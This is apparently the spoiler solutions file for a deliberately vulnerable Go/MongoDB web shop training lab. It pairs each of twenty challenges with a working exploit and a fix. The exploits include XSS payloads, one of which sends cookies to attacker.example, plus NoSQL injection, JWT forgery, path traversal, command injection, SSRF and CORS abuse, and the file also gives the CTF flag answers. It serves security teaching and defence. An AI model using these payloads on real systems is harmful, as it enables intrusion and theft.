# Solutions (spoilers!)

> Try [`docs/CHALLENGES.md`](../docs/CHALLENGES.md) first. Each write-up shows the exploit, the vulnerable code, and how to fix it properly.
>
> All commands assume the app runs at `http://127.0.0.1:8080` and that `$C` is a cookie jar for a logged-in user, e.g.
> `curl -c c.txt -d 'username=me&email=me@x.io&password=pw' http://127.0.0.1:8080/register; C=c.txt`.
> `scripts/verify.sh` automates every exploit below.

---

## GB-01 · Reflected XSS
**Exploit:** `http://127.0.0.1:8080/search?q=<script>alert(document.cookie)</script>`

**Root cause:** `internal/handlers/products.go` builds the heading with `fmt.Sprintf` and wraps it in `template.HTML`, which disables `html/template`'s escaping.

**Fix:** pass `q` as plain data and let the template build the markup: `{{len .Products}} result(s) for <em>{{.Q}}</em>`. Never convert user input to `template.HTML`. Add a strict `Content-Security-Policy` as defence in depth.

## GB-02 · Stored XSS
**Exploit:** post a review with `<img src=x onerror="fetch('https://attacker.example/?c='+document.cookie)">`.

**Root cause:** `product.html` renders the body with the `raw` template func.

**Fix:** remove `raw`, render `{{.Body}}`. If formatting is really needed, use Markdown and an allow-list sanitiser such as `bluemonday`. Set the session cookie with `HttpOnly`, `Secure` and `SameSite=Lax`.

## GB-03 · Username enumeration
**Exploit:** `curl -d 'username=nobody&password=x' /login` → "No account found"; `username=admin` → "Incorrect password". Then brute-force at will.

**Fix:** one generic message ("Invalid username or password"), constant-time comparison, same response time for both branches, rate limiting / lockout per account and IP, optional MFA.

## GB-04 · IDOR on orders 🚩 `BAZAAR{0rd3r_1d0r_n0_0wn3rsh1p}`
**Exploit:** logged in as anyone, open `/orders/1001` (or `GET /api/orders/1001`).

**Root cause:** `orderByNumber` filters only by `number`.

**Fix:** always scope by owner: `bson.M{"number": n, "user_id": currentUserID}` (admins excepted explicitly). Return 404, not 403, for other users' objects.

## GB-05 · Excessive data exposure 🚩 `BAZAAR{1d0r_r3v34ls_4dm1n_n0t3s}`
**Exploit:**
```bash
ADMIN_ID=$(curl -s /api/products/gopher-plush/reviews | jq -r '.[]|select(.username=="admin").user_id')
curl -s -b $C /api/users/$ADMIN_ID
```
**Root cause:** the `User` model is serialised as-is (hash, note) and the endpoint does no authorisation.

**Fix:** use dedicated response DTOs (`PublicUser{Username}`), tag secrets `json:"-"`, and only let users read their own record.

## GB-06 · Unsalted MD5
**Exploit:** take the hash from GB-05 (`0571749e2ac330a7455809c6b0e7af90`) and run `hashcat -m 0 hash.txt rockyou.txt` → `sunshine`.

**Fix:** `golang.org/x/crypto/bcrypt` (`bcrypt.GenerateFromPassword(pw, 12)`) or argon2id. Never MD5/SHA-x for passwords.

## GB-07 · Path traversal 🚩 `BAZAAR{p4th_tr4v3rs4l_1nv01c3s}`
**Exploit:** `/invoices/download?file=../secret/flag.txt` or `?file=../../../../etc/passwd`.

**Root cause:** `filepath.Join` cleans `..` but does not keep you inside the base directory. There is also no ownership check.

**Fix:** look the invoice up via the order (after an owner check) instead of taking a file name; or use `os.Root` (Go 1.24+) / `filepath.IsLocal(name)` and reject anything else.

## GB-08 · Open redirect
**Exploit:** `http://127.0.0.1:8080/logout?next=https://evil.example/login`.

**Fix:** only allow relative paths (`strings.HasPrefix(next, "/") && !strings.HasPrefix(next, "//")`) or an allow-list of destinations.

## GB-09 · NoSQL injection login bypass
**Exploit:**
```bash
curl -s -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":{"$ne":""}}' /api/login
```
**Root cause:** `apiLogin` decodes into `map[string]any` and puts non-string values straight into the filter.

**Fix:** decode into a typed struct (`struct{Username, Password string}`), look the user up by username only, and verify the password in Go with bcrypt.

## GB-10 · Hidden products 🚩 `BAZAAR{h1dd3n_pr0duct_n0sql_f1lt3r}`
**Exploit:** `curl -G --data-urlencode 'filter={"hidden":true}' /api/products`

**Root cause:** user keys overwrite the server's `hidden: false`.

**Fix:** never accept raw query documents from clients. Expose explicit parameters (`?name=`, `?max_price=`), build the filter server-side, and apply security constraints last (or with `$and`).

## GB-11 · Mass assignment
**Exploit:** `curl -b $C -c $C -H 'Content-Type: application/json' -d '{"role":"admin","balance":1e9}' /api/profile` then open `/admin`. The HTML form works too if you add a `role` field in devtools.

**Fix:** bind to a struct containing only editable fields (`Email`, `Address`) and `$set` exactly those.

## GB-12 · Negative quantity 🚩 `BAZAAR{n3g4t1v3_qu4nt1ty_r1ch3s}`
**Exploit:**
```bash
curl -b $C -H 'Content-Type: application/json' -d '{"items":[{"slug":"channel-socks","quantity":-125000}]}' /api/checkout
curl -b $C -H 'Content-Type: application/json' -d '{"items":[{"slug":"golden-gopher","quantity":1}]}' /api/checkout
```
**Fix:** validate `1 <= quantity <= maxPerOrder` server-side; reject totals `<= 0`; perform the balance and stock updates conditionally and atomically (`{"balance": {"$gte": total}}`, `{"stock": {"$gte": qty}}`) inside a transaction.

## GB-13 · Weak JWT secret
**Exploit:** copy the `session` cookie and run `hashcat -m 16500 jwt.txt rockyou.txt` → `sunshine`. Re-sign a token with `"role":"admin"` (e.g. on jwt.io or with `openssl dgst -sha256 -hmac sunshine`, see `scripts/verify.sh`).

**Fix:** a random secret of at least 32 bytes from a secrets manager, never a default; short expiry; and re-check the role from the database for privileged actions.

## GB-14 · SSRF 🚩 `BAZAAR{ssrf_r34ch3s_1nt3rn4l}`
**Exploit:** `curl -b $C -H 'Content-Type: application/json' -d '{"url":"http://127.0.0.1:8080/internal/metadata"}' /api/image-preview`

**Fix:** allow-list schemes and hosts; resolve DNS and block loopback, private, link-local and metadata ranges *at connect time* (custom `net.Dialer.Control`) to defeat DNS rebinding; don't follow redirects blindly; never return the raw upstream body.

## GB-15 · Command injection
**Exploit:** as admin, submit `127.0.0.1; id` (or `$(cat /etc/passwd)`) to the diagnostics form.

**Fix:** never go through a shell: `exec.Command("ping", "-c", "1", host)` after validating `host` with `net.ParseIP` or a strict hostname regex. Better: do the connectivity check in Go (`net.DialTimeout`).

## GB-16 · Debug endpoint
**Exploit:** `curl /debug/config` → JWT secret and Mongo URI. Also note raw database errors shown on error pages.

**Fix:** debug off by default, debug routes behind admin auth or a separate localhost-only listener, generic error pages with server-side logging.

## GB-17 · JWT `alg: none`
**Exploit:**
```bash
H=$(printf '{"alg":"none","typ":"JWT"}' | base64 | tr '+/' '-_' | tr -d '=')
P=$(printf '{"sub":"x","username":"ghost","role":"admin"}' | base64 | tr '+/' '-_' | tr -d '=')
curl -b "session=$H.$P." /admin
```
**Fix:** pin the expected algorithm on the server side and reject everything else. Prefer a maintained library (e.g. `github.com/golang-jwt/jwt/v5` with `jwt.WithValidMethods([]string{"HS256"})`).

## GB-18 · Predictable reset token
**Exploit:** request a reset for the victim, note the `Date` response header, then try `md5("<username>:<unix-seconds>")` for a few seconds either side on `POST /reset`.

**Fix:** 32 bytes from `crypto/rand`, store only its hash, expire after ~15 minutes, single use, and actually deliver it out-of-band (e-mail).

## GB-19 · Coupon race
**Exploit:** fire 5–10 identical `POST /api/checkout` requests with `"coupon":"GOPHER50"` in parallel (`&` in bash, Burp Turbo Intruder, or `xargs -P`). Several succeed.

**Root cause:** check (`CountDocuments`) and use (`InsertOne`) are separate steps with a 400 ms gap.

**Fix:** make the check-and-set atomic, e.g. a `coupon_redemptions` collection with a unique index on `{user_id, code}` inserted *before* the order, or a transaction.

## GB-20 · CORS misconfiguration
**Exploit:** host this on any origin while the victim is logged in:
```html
<script>fetch('http://127.0.0.1:8080/api/me',{credentials:'include'}).then(r=>r.text()).then(alert)</script>
```
**Fix:** allow-list exact trusted origins; never reflect `Origin` together with `Access-Control-Allow-Credentials: true`. Use `SameSite` cookies.

## Bonus · Admin panel flag 🚩 `BAZAAR{w3lc0m3_t0_th3_4dm1n_p4n3l}`
Shown on `/admin` once you get there via GB-09, GB-11, GB-13 or GB-17.
